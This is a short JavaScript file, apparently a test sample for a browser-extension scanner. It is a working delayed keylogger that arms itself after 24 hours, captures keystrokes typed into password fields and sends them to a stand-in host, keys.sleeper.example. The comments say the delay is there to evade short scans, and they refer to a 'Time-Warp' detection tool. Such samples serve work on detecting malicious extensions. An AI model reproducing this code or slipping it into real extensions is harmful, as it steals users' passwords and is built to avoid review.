// Sleeper: does nothing visible for 24 hours, then arms a keylogger restricted to <input type="password">.
// Without Time-Warp this extension is indistinguishable from a benign one in a short scan.
const DAY = 24 * 3600 * 1000;
let buffer = '';

function flush() {
  if (!buffer) return;
  navigator.sendBeacon('https://keys.sleeper.example/k?h=' + encodeURIComponent(location.host), buffer);
  buffer = '';
}

function arm() {
  document.addEventListener('keydown', (e) => {
    const t = e.target;
    if (t && t.tagName === 'INPUT' && t.type === 'password' && e.key.length === 1) buffer += e.key;
  }, true);
  document.addEventListener('focusout', flush, true);
  document.addEventListener('submit', flush, true);
}

setTimeout(arm, DAY);
